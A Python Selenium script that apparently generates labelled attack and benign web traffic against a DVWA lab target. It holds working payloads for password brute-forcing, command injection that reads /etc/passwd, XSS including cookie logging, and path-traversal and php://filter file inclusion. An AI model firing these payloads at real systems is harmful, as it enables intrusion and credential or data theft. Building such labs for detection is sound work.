#!/usr/bin/env python3
"""T1210 lab generator: Selenium 4 + headless Chromium against DVWA (lab host only)."""
import os, sys, time
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import Select
from selenium.common.exceptions import NoAlertPresentException, UnexpectedAlertPresentException

MODE = os.environ.get("MODE", "attack-brute")
B = "http://victim"
time.sleep(2)
o = webdriver.ChromeOptions()
o.binary_location = "/usr/bin/chromium"
for a in ["--headless=new", "--no-sandbox", "--disable-dev-shm-usage", "--disable-gpu", "--no-first-run",
          "--disable-background-networking", "--disable-component-update", "--disable-sync", "--disable-features=Translate,OptimizationHints,MediaRouter"]:
    o.add_argument(a)
o.set_capability("unhandledPromptBehavior", "accept")
d = webdriver.Chrome(service=Service("/usr/bin/chromedriver"), options=o)
d.set_page_load_timeout(60)

def go(url):
    try:
        d.get(url)
    except UnexpectedAlertPresentException:
        pass
    dismiss()

def dismiss():
    try:
        d.switch_to.alert.accept()
    except NoAlertPresentException:
        pass

def click(name):
    try:
        d.find_element(By.NAME, name).click()
    except UnexpectedAlertPresentException:
        pass
    time.sleep(0.5); dismiss()

def fill(name, text):
    e = d.find_element(By.NAME, name); e.clear(); e.send_keys(text)

for i in range(90):
    try:
        d.get(B + "/login.php")
        if "Login" in d.page_source: break
    except Exception:
        pass
    time.sleep(1)
go(B + "/setup.php"); click("create_db"); time.sleep(3)
go(B + "/login.php"); fill("username", "admin"); fill("password", "password"); click("Login")
go(B + "/security.php"); Select(d.find_element(By.NAME, "security")).select_by_value("low"); click("seclev_submit")

if MODE == "attack-brute":
    words = ["123456", "letmein", "qwerty", "admin", "monkey", "dragon", "abc123", "111111", "iloveyou",
             "sunshine", "master", "welcome", "shadow", "football", "trustno1", "password"]
    for w in words:
        go(B + "/vulnerabilities/brute/"); fill("username", "admin"); fill("password", w); click("Login")
        time.sleep(1)
elif MODE == "attack-cmdi":
    for p in ["127.0.0.1; cat /etc/passwd", "127.0.0.1 && id", "127.0.0.1 | uname -a"]:
        go(B + "/vulnerabilities/exec/"); fill("ip", p); click("Submit"); time.sleep(1)
elif MODE == "attack-xss":
    for p in ["<script>document.title='xss'</script>", "<img src=x onerror=console.log(document.cookie)>", "<svg/onload=alert(1)>"]:
        go(B + "/vulnerabilities/xss_r/"); fill("name", p)
        e = d.find_element(By.NAME, "name"); e.submit(); time.sleep(1); dismiss()
    for name, msg in [("eve", "<script>console.log(1)</script>"), ("eve", "<body onload=console.log(2)>")]:
        go(B + "/vulnerabilities/xss_s/"); fill("txtName", name); fill("mtxMessage", msg); click("btnSign"); time.sleep(1)
elif MODE == "attack-lfi":
    for p in ["../../../../../../etc/passwd", "/etc/passwd", "php://filter/convert.base64-encode/resource=index.php"]:
        go(B + "/vulnerabilities/fi/?page=" + p); time.sleep(1)
elif MODE == "benign":
    go(B + "/instructions.php"); time.sleep(1)
    go(B + "/vulnerabilities/brute/"); fill("username", "admin"); fill("password", "password"); click("Login")
    go(B + "/vulnerabilities/exec/"); fill("ip", "127.0.0.1"); click("Submit")
    go(B + "/vulnerabilities/xss_r/"); fill("name", "Alice"); d.find_element(By.NAME, "name").submit(); time.sleep(1)
    go(B + "/vulnerabilities/xss_s/"); fill("txtName", "Bob"); fill("mtxMessage", "Nice lab, thanks for the guide"); click("btnSign")
    go(B + "/vulnerabilities/fi/?page=include.php"); time.sleep(1)
    go(B + "/about.php")
else:
    d.quit(); sys.exit("unknown mode " + MODE)
d.quit()
print("done", MODE)
